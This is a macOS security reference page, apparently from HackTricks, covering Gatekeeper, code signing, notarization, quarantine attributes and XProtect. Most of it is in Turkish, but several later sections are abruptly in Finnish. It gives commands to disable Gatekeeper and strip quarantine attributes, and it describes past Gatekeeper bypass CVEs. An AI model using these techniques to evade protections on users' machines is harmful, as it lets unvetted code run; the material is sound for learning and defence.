# <span class="translation-source-anchor" id="macos-gatekeeper--quarantine--xprotect"></span>macOS Gatekeeper / Karantina / XProtect

{{#include ../../../banners/hacktricks-training.md}}


## Gatekeeper

**Gatekeeper** , Mac işletim sistemleri için geliştirilmiş bir güvenlik özelliğidir ve kullanıcıların sistemlerinde **yalnızca güvenilir yazılımları çalıştırmasını** sağlamak üzere tasarlanmıştır. Kullanıcının indirdiği ve **App Store dışındaki kaynaklardan** (ör. bir uygulama, eklenti veya yükleme paketi) açmaya çalıştığı yazılımları **doğrulayarak** çalışır.

Gatekeeper'ın temel mekanizması **doğrulama** sürecidir. İndirilen yazılımın **tanınmış bir geliştirici tarafından imzalanıp imzalanmadığını** kontrol ederek yazılımın gerçekliğini doğrular. Ayrıca yazılımın **Apple tarafından noter onayından geçirilip geçirilmediğini** denetler; böylece bilinen kötü amaçlı içerik barındırmadığını ve noter onayından sonra üzerinde değişiklik yapılmadığını doğrular.

Gatekeeper, indirilen yazılım ilk kez açılırken kullanıcıdan **açılmasını onaylamasını isteyerek** kullanıcı denetimini ve güvenliği de güçlendirir. Bu koruma, kullanıcıların zararsız bir veri dosyası sanabilecekleri potansiyel olarak zararlı çalıştırılabilir kodları yanlışlıkla çalıştırmalarını önlemeye yardımcı olur.

### <span class="translation-source-anchor" id="application-signatures"></span>Uygulama İmzaları

Kod imzaları olarak da bilinen uygulama imzaları, Apple'ın güvenlik altyapısının kritik bir bileşenidir. Yazılımın yazarının (geliştiricinin) kimliğini **doğrulamak** ve kodun son imzalanmasından bu yana değiştirilmediğinden emin olmak için kullanılırlar.

İşleyişi şöyledir:

1. **Uygulamayı imzalama:** Geliştirici, uygulamasını dağıtmaya hazır olduğunda **uygulamayı özel bir anahtar kullanarak imzalar**. Bu özel anahtar, geliştirici Apple Developer Program'a kaydolduğunda **Apple'ın geliştiriciye verdiği bir sertifikayla** ilişkilidir. İmzalama işlemi, uygulamanın tüm bileşenlerinin kriptografik özetini oluşturmayı ve bu özeti geliştiricinin özel anahtarıyla şifrelemeyi içerir.
2. **Uygulamayı dağıtma:** İmzalanmış uygulama, ilgili ortak anahtarı içeren geliştirici sertifikasıyla birlikte kullanıcılara dağıtılır.
3. **Uygulamayı doğrulama:** Kullanıcı uygulamayı indirip çalıştırmayı denediğinde, Mac işletim sistemi özeti çözmek için geliştiricinin sertifikasındaki ortak anahtarı kullanır. Ardından uygulamanın mevcut durumuna göre özeti yeniden hesaplar ve şifresi çözülmüş özetle karşılaştırır. Özetler eşleşirse **uygulamanın geliştirici tarafından imzalandıktan sonra değiştirilmediği** anlaşılır ve sistem uygulamanın çalıştırılmasına izin verir.

Uygulama imzaları, Apple'ın Gatekeeper teknolojisinin temel bir parçasıdır. Kullanıcı **internetten indirilen bir uygulamayı açmaya** çalıştığında Gatekeeper uygulama imzasını doğrular. Uygulama, Apple'ın tanınmış bir geliştiriciye verdiği sertifikayla imzalanmışsa ve kod üzerinde değişiklik yapılmamışsa Gatekeeper uygulamanın çalıştırılmasına izin verir. Aksi takdirde uygulamayı engeller ve kullanıcıyı uyarır.

macOS Catalina'dan itibaren **Gatekeeper, uygulamanın Apple tarafından noter onayından geçirilip geçirilmediğini de denetler** ve böylece ek bir güvenlik katmanı sağlar. Noter onayı sürecinde uygulama bilinen güvenlik sorunları ve kötü amaçlı kodlar açısından denetlenir. Denetimler başarıyla tamamlanırsa Apple, Gatekeeper'ın doğrulayabileceği bir bileti uygulamaya ekler.

#### <span class="translation-source-anchor" id="check-signatures"></span>İmzaları Denetleme

Bir **kötü amaçlı yazılım örneğini** incelerken ikilinin **imzasını** daima **imzalayan geliştiricinin** zaten **kötü amaçlı yazılımla** **ilişkili** olabileceğini göz önünde bulundurarak denetlemelisiniz.

```bash
# Get signer
codesign -vv -d /bin/ls 2>&1 | grep -E "Authority|TeamIdentifier"

# Check if the app’s contents have been modified
codesign --verify --verbose /Applications/Safari.app

# Get entitlements from the binary
codesign -d --entitlements :- /System/Applications/Automator.app # Check the TCC perms

# Check if the signature is valid
spctl --assess --verbose /Applications/Safari.app

# Sign a binary
codesign -s <cert-name-keychain> toolsdemo
```

### <span class="translation-source-anchor" id="notarization"></span>Noter Onayı

Apple'ın noter onayı süreci, kullanıcıları potansiyel olarak zararlı yazılımlardan korumak için ek bir güvenlik önlemi sağlar. Bu süreçte **geliştirici uygulamasını incelenmek üzere gönderir** ; incelemeyi, App Review ile karıştırılmaması gereken **Apple Noter Onayı Hizmeti** gerçekleştirir. Bu hizmet, gönderilen yazılımları **otomatik bir sistemle** inceler; **kötü amaçlı içerik** bulunup bulunmadığını ve kod imzalamayla ilgili olası sorunları denetler.

Yazılım bu denetimden **sorunsuz geçerse** Noter Onayı Hizmeti bir noter onayı bileti oluşturur. Geliştiricinin daha sonra **bu bileti yazılıma eklemesi** gerekir; bu işleme “zımbalama” denir. Ayrıca noter onayı bileti çevrimiçi olarak da yayımlanır ve Apple'ın güvenlik teknolojisi Gatekeeper bu bilete erişebilir.

Kullanıcı yazılımı ilk kez yüklediğinde veya çalıştırdığında, noter onayı biletinin mevcut olması — yürütülebilir dosyaya zımbalanmış ya da çevrimiçi bulunmuş olsun — **Gatekeeper'a yazılımın Apple tarafından noter onayından geçtiğini bildirir**. Bunun sonucunda Gatekeeper, ilk açılış iletişim kutusunda yazılımın Apple tarafından kötü amaçlı içeriğe karşı denetlendiğini belirten açıklayıcı bir mesaj görüntüler. Böylece bu süreç, kullanıcıların sistemlerine yükledikleri veya çalıştırdıkları yazılımların güvenliğine duydukları güveni artırır.

### <span class="translation-source-anchor" id="spctl--syspolicyd"></span>spctl ve syspolicyd

> [!CAUTION]
> Sequoia sürümünden itibaren **`spctl`** 'nin Gatekeeper yapılandırmasını değiştirmeye artık izin vermediğini unutmayın.

**`spctl`** , Gatekeeper'ı listelemek ve onunla etkileşim kurmak için kullanılan CLI aracıdır (`syspolicyd` arka plan programıyla XPC mesajları üzerinden). Örneğin, GateKeeper'ın **durumunu** şu şekilde görüntüleyebilirsiniz:

```bash
# Check the status
spctl --status
```

> [!CAUTION]
> GateKeeper imza denetimlerinin her dosyada değil, yalnızca **Quarantine özniteliğine sahip dosyalarda** yapıldığını unutmayın.

GateKeeper, bir ikili dosyanın yürütülüp yürütülemeyeceğini **tercihlere ve imzaya** göre denetler:

<figure><img src="../../../images/image (1150).png" alt=""><figcaption></figcaption></figure>

**`syspolicyd`** , Gatekeeper'ı yürütmekten sorumlu ana arka plan programıdır. Bir veritabanını `/var/db/SystemPolicy` konumunda tutar; veritabanını destekleyen kodu [burada](https://opensource.apple.com/source/Security/Security-58286.240.4/OSX/libsecurity_codesigning/lib/policydb.cpp) bulabilirsiniz ve SQL şablonunu [burada](https://opensource.apple.com/source/Security/Security-58286.240.4/OSX/libsecurity_codesigning/lib/syspolicy.sql) bulabilirsiniz. Veritabanının SIP tarafından kısıtlanmadığını ve root tarafından yazılabildiğini; diğer veritabanının bozulması durumunda özgün yedek olarak `/var/db/.SystemPolicy-default` veritabanının kullanıldığını unutmayın.

Ayrıca **`/var/db/gke.bundle`** ve **`/var/db/gkopaque.bundle`** paketleri, veritabanına eklenen kuralları içeren dosyalar barındırır. Bu veritabanını root olarak şu komutla inceleyebilirsiniz:

```bash
# Open database
sqlite3 /var/db/SystemPolicy

# Get allowed rules
SELECT requirement,allow,disabled,label from authority where label != 'GKE' and disabled=0;
requirement|allow|disabled|label
anchor apple generic and certificate 1[subject.CN] = "Apple Software Update Certification Authority"|1|0|Apple Installer
anchor apple|1|0|Apple System
anchor apple generic and certificate leaf[field.1.2.840.113635.100.6.1.9] exists|1|0|Mac App Store
anchor apple generic and certificate 1[field.1.2.840.113635.100.6.2.6] exists and (certificate leaf[field.1.2.840.113635.100.6.1.14] or certificate leaf[field.1.2.840.113635.100.6.1.13]) and notarized|1|0|Notarized Developer ID
[...]
```

**`syspolicyd`** ayrıca `assess`, `update`, `record` ve `cancel` gibi farklı işlemler sunan bir XPC sunucusu da sağlar. Bu işlemlere **`Security.framework`'ün `SecAssessment*`** API'leriyle de erişilebilir; **`spctl`** ise XPC üzerinden **`syspolicyd`** ile iletişim kurar.

İlk kuralın "**App Store**" ile, ikinci kuralın ise "**Developer ID**" ile bittiğine ve önceki görüntüde **App Store’dan gelen uygulamaların ve kimliği doğrulanmış geliştiricilerin uygulamalarının çalıştırılmasına izin verildiğine** dikkat edin.\
Bu ayarı App Store olarak **değiştirirseniz** , "**Notarized Developer ID" kuralları kaybolur**.

Ayrıca **GKE türünde** binlerce kural vardır:

```bash
SELECT requirement,allow,disabled,label from authority where label = 'GKE' limit 5;
cdhash H"b40281d347dc574ae0850682f0fd1173aa2d0a39"|1|0|GKE
cdhash H"5fd63f5342ac0c7c0774ebcbecaf8787367c480f"|1|0|GKE
cdhash H"4317047eefac8125ce4d44cab0eb7b1dff29d19a"|1|0|GKE
cdhash H"0a71962e7a32f0c2b41ddb1fb8403f3420e1d861"|1|0|GKE
cdhash H"8d0d90ff23c3071211646c4c9c607cdb601cb18f"|1|0|GKE
```

Bunlar, şu kaynaklardan gelen karmalardır:

- `/var/db/SystemPolicyConfiguration/gke.bundle/Contents/Resources/gke.auth`
- `/var/db/gke.bundle/Contents/Resources/gk.db`
- `/var/db/gkopaque.bundle/Contents/Resources/gkopaque.db`

Önceki bilgileri şu komutla da listeleyebilirsiniz:

```bash
sudo spctl --list
```

**`--master-disable`** ve **`--global-disable`** **`spctl`** seçenekleri bu imza denetimlerini tamamen **devre dışı bırakır** :

```bash
# Disable GateKeeper
spctl --global-disable
spctl --master-disable

# Enable it
spctl --global-enable
spctl --master-enable
```

Tamamen etkinleştirildiğinde yeni bir seçenek görünür:

<figure><img src="../../../images/image (1151).png" alt=""><figcaption></figcaption></figure>

Bir uygulamanın GateKeeper tarafından çalıştırılmasına izin verilip verilmeyeceğini şu komutla **kontrol edebilirsiniz** :

```bash
spctl --assess -v /Applications/App.app
```

macOS 14 ve sonraki sürümlerde **`syspolicy_check`** , uygulama paketleri için dağıtım öncesinde kullanılabilecek yararlı, üst düzey bir denetim aracıdır. Tek başına alınan bir `spctl` sonucuna kıyasla güvenilir yürütme konusunda daha işe yarar tanılama bilgileri sağlar. Bununla birlikte Apple, karantina bilgisinin aktarımını da sınadığı için gerçek indirme/çıkarma/ilk başlatma sürecinin test edilmesini önermeye devam eder.<sup>[[14]](#references)</sup>

```bash
# Check the complete app bundle before distribution
syspolicy_check distribution /path/to/App.app

# Keep the lower-level assessment when comparing policy outcomes
spctl --assess --type execute -vv /path/to/App.app
```

Belirli uygulamaların çalıştırılmasına izin vermek için GateKeeper’a şu komutla yeni kurallar ekleyebilirsiniz:

```bash
# Check if allowed - nop
spctl --assess -v /Applications/App.app
/Applications/App.app: rejected
source=no usable signature

# Add a label and allow this label in GateKeeper
sudo spctl --add --label "whitelist" /Applications/App.app
sudo spctl --enable --label "whitelist"

# Check again - yep
spctl --assess -v /Applications/App.app
/Applications/App.app: accepted
```

**Çekirdek uzantılarına** gelince, `/var/db/SystemPolicyConfiguration` klasöründe yüklenmesine izin verilen kext’lerin listelerini içeren dosyalar bulunur. Ayrıca `spctl`, önceden onaylanmış yeni çekirdek uzantıları ekleyebildiğinden `com.apple.private.iokit.nvram-csr` yetkisine sahiptir. Bu uzantıların `kext-allowed-teams` anahtarı altında NVRAM’e de kaydedilmesi gerekir.

#### <span class="translation-source-anchor" id="managing-gatekeeper-on-macos-15-sequoia-and-later"></span>macOS 15 (Sequoia) ve sonraki sürümlerde Gatekeeper’ı yönetme

- Finder’daki uzun süredir kullanılan **Ctrl+Open / Sağ tıklama → Aç** atlatma yöntemi kaldırıldı; ilk engelleme iletişim kutusundan sonra kullanıcıların engellenen uygulamaya açıkça **Sistem Ayarları → Gizlilik ve Güvenlik → Yine de Aç** bölümünden izin vermesi gerekir.<sup>[[4]](#references)</sup>
- `spctl --master-disable/--global-disable` komutları artık gözetimsiz ilke değişiklikleri için kabul edilmiyor. Kural veritabanını veya genel değerlendirme durumunu değiştiren işlemler kullanımdan kaldırılmıştır; bu nedenle değerlendirme için `spctl` kullanın, uygulama zorlamasını ise kullanıcı arayüzü veya MDM üzerinden yapılandırın.

macOS 15 Sequoia’dan itibaren son kullanıcılar Gatekeeper ilkesini artık `spctl` üzerinden değiştiremez. Yönetim, Sistem Ayarları üzerinden veya `com.apple.systempolicy.control` yükünü içeren bir MDM yapılandırma profili dağıtılarak gerçekleştirilir. App Store’dan gelen uygulamalara ve kimliği doğrulanmış geliştiricilerin uygulamalarına (ancak “Anywhere” seçeneğine değil) izin veren örnek profil parçası:

<details>
<summary>App Store’dan gelen uygulamalara ve kimliği doğrulanmış geliştiricilerin uygulamalarına izin veren MDM profili</summary>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
  <key>PayloadContent</key>
  <array>
    <dict>
      <key>PayloadType</key>
      <string>com.apple.systempolicy.control</string>
      <key>PayloadVersion</key>
      <integer>1</integer>
      <key>PayloadIdentifier</key>
      <string>com.example.gatekeeper</string>
      <key>EnableAssessment</key>
      <true/>
      <key>AllowIdentifiedDevelopers</key>
      <true/>
    </dict>
  </array>
  <key>PayloadType</key>
  <string>Configuration</string>
  <key>PayloadIdentifier</key>
  <string>com.example.profile.gatekeeper</string>
  <key>PayloadUUID</key>
  <string>00000000-0000-0000-0000-000000000000</string>
  <key>PayloadVersion</key>
  <integer>1</integer>
  <key>PayloadDisplayName</key>
  <string>Gatekeeper</string>
</dict>
</plist>
```

</details>

### <span class="translation-source-anchor" id="quarantine-files"></span>Karantina Dosyaları

Bir uygulama veya dosya **indirildiğinde** , web tarayıcıları veya e-posta istemcileri gibi belirli macOS **uygulamaları** , indirilen dosyaya genellikle “**karantina işareti**” olarak bilinen bir **genişletilmiş dosya özniteliği ekler**. Bu öznitelik, dosyanın güvenilmeyen bir kaynaktan (internet) geldiğini ve olası riskler taşıdığını belirtmek için bir güvenlik önlemi olarak dosyayı **işaretler** . Ancak tüm uygulamalar bu özniteliği eklemez; örneğin yaygın BitTorrent istemci yazılımları genellikle bu işlemi atlar.

**Karantina işaretinin varlığı, kullanıcı dosyayı çalıştırmaya çalıştığında macOS'in Gatekeeper güvenlik özelliğini devreye sokar**.

**Karantina işaretinin bulunmadığı** durumlarda (bazı BitTorrent istemcileri aracılığıyla indirilen dosyalarda olduğu gibi), Gatekeeper'ın **denetimleri yapılmayabilir**. Bu nedenle kullanıcılar, daha az güvenli veya bilinmeyen kaynaklardan indirilen dosyaları açarken dikkatli olmalıdır.

> [!NOTE] > **Denetleme** , kod imzalarının **geçerliliğini** doğrulamak; kodun ve birlikte sunulan tüm kaynaklarının kriptografik **özetlerini** oluşturmayı içeren, **yoğun kaynak kullanan** bir işlemdir. Ayrıca, sertifika geçerliliğini denetlemek, sertifikanın verildikten sonra iptal edilip edilmediğini öğrenmek için Apple sunucularına yönelik bir **çevrimiçi denetim** yapılmasını gerektirir. Bu nedenlerle, her uygulama başlatıldığında kod imzasını ve noter onayını bütünüyle denetlemek **uygulanabilir değildir**.
>
> Bu nedenle, bu denetimler **yalnızca karantina özniteliğine sahip uygulamalar çalıştırılırken yapılır.**

> [!WARNING]
> Bu öznitelik, dosyayı **oluşturan/indiren uygulama tarafından ayarlanmalıdır** .
>
> Ancak korumalı alan içinde çalışan dosyalar, oluşturdukları her dosyaya bu özniteliği ekler. Korumalı alan dışında çalışan uygulamalar ise bu özniteliği kendileri ayarlayabilir veya [**LSFileQuarantineEnabled**](https://developer.apple.com/documentation/bundleresources/information_property_list/lsfilequarantineenabled?language=objc) anahtarını sistemin oluşturulan dosyalara `com.apple.quarantine` genişletilmiş özniteliğini eklemesini sağlayan **Info.plist** dosyasında belirtebilir,

Ayrıca, **`qtn_proc_apply_to_self`** işlevini çağıran bir süreç tarafından oluşturulan tüm dosyalar karantinaya alınır. Ya da **`qtn_file_apply_to_path`** API'si, belirtilen dosya yoluna karantina özniteliğini ekler.

Durumunu **denetlemek ve etkinleştirmek/devre dışı bırakmak** (root yetkisi gerekir) için:

```bash
spctl --status
assessments enabled

spctl --enable
spctl --disable
#You can also allow nee identifies to execute code using the binary "spctl"
```

Bir dosyanın karantina genişletilmiş özniteliğine sahip olup olmadığını **öğrenmek** için:

```bash
xattr file.png
com.apple.macl
com.apple.quarantine
```

**genişletilmiş** **özniteliklerin** **değerini** denetleyip karantina özniteliğini hangi uygulamanın yazdığını öğrenmek için:

```bash
xattr -l portada.png
com.apple.macl:
00000000  03 00 53 DA 55 1B AE 4C 4E 88 9D CA B7 5C 50 F3  |..S.U..LN.....P.|
00000010  16 94 03 00 27 63 64 97 98 FB 4F 02 84 F3 D0 DB  |....'cd...O.....|
00000020  89 53 C3 FC 03 00 27 63 64 97 98 FB 4F 02 84 F3  |.S....'cd...O...|
00000030  D0 DB 89 53 C3 FC 00 00 00 00 00 00 00 00 00 00  |...S............|
00000040  00 00 00 00 00 00 00 00                          |........|
00000048
com.apple.quarantine: 00C1;607842eb;Brave;F643CD5F-6071-46AB-83AB-390BA944DEC5
# 00c1 -- The user has been allowed to execute this file (QTN_FLAG_USER_APPROVED = 0x0040)
# 607842eb -- Timestamp
# Brave -- App
# F643CD5F-6071-46AB-83AB-390BA944DEC5 -- UID assigned to the file downloaded
```

Aslında bir süreç, "oluşturduğu dosyalara karantina işaretleri ekleyebilir" (oluşturulan bir dosyaya USER_APPROVED işaretini eklemeyi denedim ama eklenmedi):

<details>

<summary>Kaynak kodu: karantina işaretlerini uygula</summary>

```c
#include <stdio.h>
#include <stdlib.h>

enum qtn_flags {
    QTN_FLAG_DOWNLOAD = 0x0001,
    QTN_FLAG_SANDBOX = 0x0002,
    QTN_FLAG_HARD = 0x0004,
    QTN_FLAG_USER_APPROVED = 0x0040,
};

#define qtn_proc_alloc _qtn_proc_alloc
#define qtn_proc_apply_to_self _qtn_proc_apply_to_self
#define qtn_proc_free _qtn_proc_free
#define qtn_proc_init _qtn_proc_init
#define qtn_proc_init_with_self _qtn_proc_init_with_self
#define qtn_proc_set_flags _qtn_proc_set_flags
#define qtn_file_alloc _qtn_file_alloc
#define qtn_file_init_with_path _qtn_file_init_with_path
#define qtn_file_free _qtn_file_free
#define qtn_file_apply_to_path _qtn_file_apply_to_path
#define qtn_file_set_flags _qtn_file_set_flags
#define qtn_file_get_flags _qtn_file_get_flags
#define qtn_proc_set_identifier _qtn_proc_set_identifier

typedef struct _qtn_proc *qtn_proc_t;
typedef struct _qtn_file *qtn_file_t;

int qtn_proc_apply_to_self(qtn_proc_t);
void qtn_proc_init(qtn_proc_t);
int qtn_proc_init_with_self(qtn_proc_t);
int qtn_proc_set_flags(qtn_proc_t, uint32_t flags);
qtn_proc_t qtn_proc_alloc();
void qtn_proc_free(qtn_proc_t);
qtn_file_t qtn_file_alloc(void);
void qtn_file_free(qtn_file_t qf);
int qtn_file_set_flags(qtn_file_t qf, uint32_t flags);
uint32_t qtn_file_get_flags(qtn_file_t qf);
int qtn_file_apply_to_path(qtn_file_t qf, const char *path);
int qtn_file_init_with_path(qtn_file_t qf, const char *path);
int qtn_proc_set_identifier(qtn_proc_t qp, const char* bundleid);

int main() {

  qtn_proc_t qp = qtn_proc_alloc();
  qtn_proc_set_identifier(qp, "xyz.hacktricks.qa");
  qtn_proc_set_flags(qp, QTN_FLAG_DOWNLOAD | QTN_FLAG_USER_APPROVED);
  qtn_proc_apply_to_self(qp);
  qtn_proc_free(qp);

  FILE *fp;
  fp = fopen("thisisquarantined.txt", "w+");
  fprintf(fp, "Hello Quarantine\n");
  fclose(fp);

  return 0;

}
```

</details>

Bu özniteliği **kaldırmak** için:

```bash
xattr -d com.apple.quarantine portada.png
#You can also remove this attribute from every file with
find . -iname '*' -print0 | xargs -0 xattr -d com.apple.quarantine
```

Karantinaya alınmış tüm dosyaları bulmak için:

```bash
find / -exec ls -ld {} \; 2>/dev/null | grep -E "[x\-]@ " | awk '{printf $9; printf "\n"}' | xargs -I {} xattr -lv {} | grep "com.apple.quarantine"
```

Karantina bilgileri, dosyanın kaynakları hakkında GUI'nin bilgi almasını sağlayan **`~/Library/Preferences/com.apple.LaunchServices.QuarantineEventsV2`** konumundaki LaunchServices tarafından yönetilen merkezi bir veritabanında da saklanır. Ayrıca bu bilgiler, kaynaklarını gizlemek isteyen uygulamalar tarafından üzerine yazılabilir. Dahası, bu işlem LaunchServices API'lerinden yapılabilir.

#### **libquarantine.dylib**

Bu kitaplık, genişletilmiş öznitelik alanlarını değiştirmeye olanak tanıyan çeşitli işlevleri dışa aktarır.

`qtn_file_*` API'leri dosya karantina politikalarını ele alırken, `qtn_proc_*` API'leri süreçlere (süreç tarafından oluşturulan dosyalara) uygulanır. Dışa aktarılmayan `__qtn_syscall_quarantine*` işlevleri, ilk argüman olarak "Quarantine" ile `mac_syscall` çağrısı yaparak istekleri `Quarantine.kext`'e gönderen politikaları uygular.

#### **Quarantine.kext**

Kernel uzantısına yalnızca sistemdeki **çekirdek önbelleği** üzerinden erişilebilir; ancak uzantının sembolleri çözümlenmiş bir sürümünü içeren [**https://developer.apple.com/**](https://developer.apple.com/) adresinden **Kernel Debug Kit'i** _indirebilirsiniz_ .

Bu Kext, tüm dosya yaşam döngüsü olaylarını yakalamak için MACF üzerinden çeşitli çağrılara kanca atar: oluşturma, açma, yeniden adlandırma, sabit bağlantı oluşturma... hatta `setxattr`, `com.apple.quarantine` genişletilmiş özniteliğinin ayarlanmasını engellemek için.

Ayrıca birkaç MIB kullanır:

- `security.mac.qtn.sandbox_enforce`: Sandbox boyunca karantinayı zorunlu kılar
- `security.mac.qtn.user_approved_exec`: Karantinaya alınan süreçler yalnızca onaylanmış dosyaları çalıştırabilir

#### <span class="translation-source-anchor" id="provenance-xattr-ventura-and-later"></span>Provenance xattr (Ventura ve sonrası)

macOS 13 Ventura, karantinaya alınmış bir uygulamanın ilk kez çalıştırılmasına izin verildiğinde doldurulan ayrı bir kaynak izleme mekanizması sundu.<sup>[[2]](#references)</sup> İki öğe oluşturulur:

- `com.apple.provenance` xattr'ı, `.app` paket dizininde bulunur (birincil anahtar ve bayraklar içeren sabit boyutlu ikili değer).
- ExecPolicy veritabanındaki `provenance_tracking` tablosunda, `/var/db/SystemPolicyConfiguration/ExecPolicy/` konumunda uygulamanın cdhash değerini ve meta verilerini saklayan bir satır.

Pratik kullanım:

```bash
# Inspect provenance xattr (if present)
xattr -p com.apple.provenance /Applications/Some.app | hexdump -C

# Observe Gatekeeper/provenance events in real time
log stream --style syslog --predicate 'process == "syspolicyd"'

# Retrieve historical Gatekeeper decisions for a specific bundle
log show --last 2d --style syslog --predicate 'process == "syspolicyd" && eventMessage CONTAINS[cd] "GK scan"'
```

### XProtect

XProtect, macOS'te yerleşik bir **kötü amaçlı yazılım önleme** özelliğidir. XProtect, bilinen kötü amaçlı yazılımlardan ve güvensiz dosya türlerinden oluşan veritabanına karşı **her uygulamayı ilk kez başlatıldığında veya değiştirildiğinde denetler** . Safari, Mail veya Mesajlar gibi belirli uygulamalar aracılığıyla bir dosya indirdiğinizde XProtect dosyayı otomatik olarak tarar. Veritabanındaki bilinen kötü amaçlı yazılımlardan biriyle eşleşirse XProtect **dosyanın çalışmasını engeller** ve sizi tehdit konusunda uyarır.

XProtect veritabanı, Apple tarafından yeni kötü amaçlı yazılım tanımlarıyla **düzenli olarak güncellenir** ; bu güncellemeler Mac'inize otomatik olarak indirilip yüklenir. Böylece XProtect, bilinen en yeni tehditlere karşı her zaman güncel kalır.

Ancak **XProtect'in tüm özelliklere sahip bir antivirüs çözümü olmadığını** belirtmek gerekir. Yalnızca bilinen tehditlerden oluşan belirli bir listeyi denetler ve çoğu antivirüs yazılımı gibi erişim sırasında tarama yapmaz.

En son XProtect güncellemesi hakkında şu komutu çalıştırarak bilgi alabilirsiniz:

```bash
system_profiler SPInstallHistoryDataType 2>/dev/null | grep -A 4 "XProtectPlistConfigData" | tail -n 5
```

XProtect, SIP tarafından korunan **/Library/Apple/System/Library/CoreServices/XProtect.bundle** konumunda bulunur. Paketin içinde XProtect'in kullandığı şu bilgileri bulabilirsiniz:

- **`XProtect.bundle/Contents/Resources/LegacyEntitlementAllowlist.plist`**: Bu cdhash değerlerine sahip kodların eski yetkilendirmeleri kullanmasına izin verir.
- **`XProtect.bundle/Contents/Resources/XProtect.meta.plist`**: BundleID ve TeamID üzerinden yüklenmesine izin verilmeyen veya minimum sürümü belirtilen eklenti ve uzantıların listesi.
- **`XProtect.bundle/Contents/Resources/XProtect.yara`**: Kötü amaçlı yazılımları tespit etmeye yönelik Yara kuralları.
- **`XProtect.bundle/Contents/Resources/gk.db`**: SQLite3-tietokanta, joka sisältää estetyt sovellukset ja TeamID-tunnukset.

Huomaa, että polussa **`/Library/Apple/System/Library/CoreServices/XProtect.app`** on toinen XProtectiin liittyvä appi, joka ei osallistu Gatekeeper-prosessiin.

> XProtect Remediator: Moderneissa macOS-versioissa Apple toimittaa pyynnöstä toimivia tarkistusohjelmia (XProtect Remediator), jotka suoritetaan säännöllisesti launchd:n kautta haittaohjelmaperheiden havaitsemiseksi ja poistamiseksi. Näitä tarkistuksia voi seurata yhdistetyistä lokeista:
>
> ```bash
> log show --last 2h --predicate 'subsystem == "com.apple.XProtectFramework" || category CONTAINS "XProtect"' --style syslog
> ```

### <span class="translation-source-anchor" id="not-gatekeeper"></span>Ei Gatekeeper

> [!CAUTION]
> Huomaa, että Gatekeeperia **ei suoriteta joka kerta** , kun suoritat sovelluksen. Vain _**AppleMobileFileIntegrity**_ (AMFI) **varmistaa suoritettavan koodin allekirjoitukset** , kun suoritat sovelluksen, jonka Gatekeeper on jo aiemmin suorittanut ja varmistanut.

Siksi aiemmin oli mahdollista suorittaa sovellus, jotta Gatekeeper tallentaisi sen välimuistiin, ja sitten **muokata sovelluksen muita kuin suoritettavia tiedostoja** (kuten Electronin asar- tai NIB-tiedostoja). Jos muita suojauksia ei ollut käytössä, sovellus **suoritettiin** **haitallisine** lisäyksineen.

Nyt tämä ei kuitenkaan ole enää mahdollista, koska macOS **estää tiedostojen muokkaamisen** sovelluspakettien sisällä. Jos siis kokeilet [Dirty NIB](../macos-proces-abuse/macos-dirty-nib.md) -hyökkäystä, huomaat, ettei sitä enää voi käyttää hyväksi. Kun olet suorittanut sovelluksen, jotta Gatekeeper tallentaa sen välimuistiin, et voi enää muokata pakettia. Jos esimerkiksi muutat Contents-hakemiston nimeksi NotCon (kuten hyökkäyksessä neuvotaan) ja suoritat sitten sovelluksen pääbinaarin, jotta Gatekeeper tallentaa sen välimuistiin, tapahtuu virhe eikä sovellusta suoriteta.

## <span class="translation-source-anchor" id="gatekeeper-bypasses"></span>Gatekeeperin ohitukset

Mitä tahansa tapaa ohittaa Gatekeeper (saada käyttäjä lataamaan jotain ja suorittamaan se, vaikka Gatekeeperin pitäisi estää se) pidetään macOS:n haavoittuvuutena. Seuraavat CVE-tunnukset on annettu tekniikoille, joilla Gatekeeper on aiemmin voitu ohittaa:

### [CVE-2021-1810](https://labs.withsecure.com/publications/the-discovery-of-cve-2021-1810)

Havaittiin, että jos tiedostot puretaan **Arkistotyökalulla** , tiedostot, joiden **polku on yli 886 merkkiä pitkä** , eivät saa com.apple.quarantine-laajennettua attribuuttia. Näin nämä tiedostot voivat tahattomasti **kiertää Gatekeeperin** tietoturvatarkistukset.<sup>[[5]](#references)</sup>

Lisätietoja on [**alkuperäisessä raportissa**](https://labs.withsecure.com/publications/the-discovery-of-cve-2021-1810).<sup>[[5]](#references)</sup>

### [CVE-2021-30990](https://ronmasas.com/posts/bypass-macos-gatekeeper)

Kun sovellus luodaan **Automatorilla**, tiedot sen suoritettavista toimista ovat tiedostossa `application.app/Contents/document.wflow`, eivät suoritettavassa tiedostossa. Suoritettava tiedosto on vain yleiskäyttöinen Automator-binaari nimeltä **Automator Application Stub**.

Siksi voit asettaa tiedoston `application.app/Contents/MacOS/Automator\ Application\ Stub` **osoittamaan symbolisella linkillä toiseen järjestelmässä olevaan Automator Application Stub -tiedostoon** , jolloin se suorittaa tiedostossa `document.wflow` olevan sisällön (komentosarjasi) **käynnistämättä Gatekeeperia** , koska varsinaisella suoritettavalla tiedostolla ei ole karanteenin xattr-attribuuttia.<sup>[[6]](#references)</sup>

Esimerkki odotetusta sijainnista: `/System/Library/CoreServices/Automator\ Application\ Stub.app/Contents/MacOS/Automator\ Application\ Stub`

Lisätietoja on [**alkuperäisessä raportissa**](https://ronmasas.com/posts/bypass-macos-gatekeeper).<sup>[[6]](#references)</sup>

### [CVE-2022-22616](https://www.jamf.com/blog/jamf-threat-labs-safari-vuln-gatekeeper-bypass/)

Tässä ohituksessa luotiin zip-tiedosto, jonka pakkaaminen aloitettiin polusta `application.app/Contents` eikä polusta `application.app`. Siksi **karanteeniattribuutti** lisättiin kaikkiin polussa **`application.app/Contents` oleviin tiedostoihin** , mutta **ei tiedostoon `application.app`**, jota Gatekeeper tarkisti, joten Gatekeeper ohitettiin, koska kun `application.app` käynnistettiin, sillä **ei ollut karanteeniattribuuttia.**<sup>[[7]](#references)</sup>

```bash
zip -r test.app/Contents test.zip
```

Daha fazla bilgi için [**orijinal rapora**](https://www.jamf.com/blog/jamf-threat-labs-safari-vuln-gatekeeper-bypass/) bakın.<sup>[[7]](#references)</sup>

### [CVE-2022-32910](https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2022-32910)

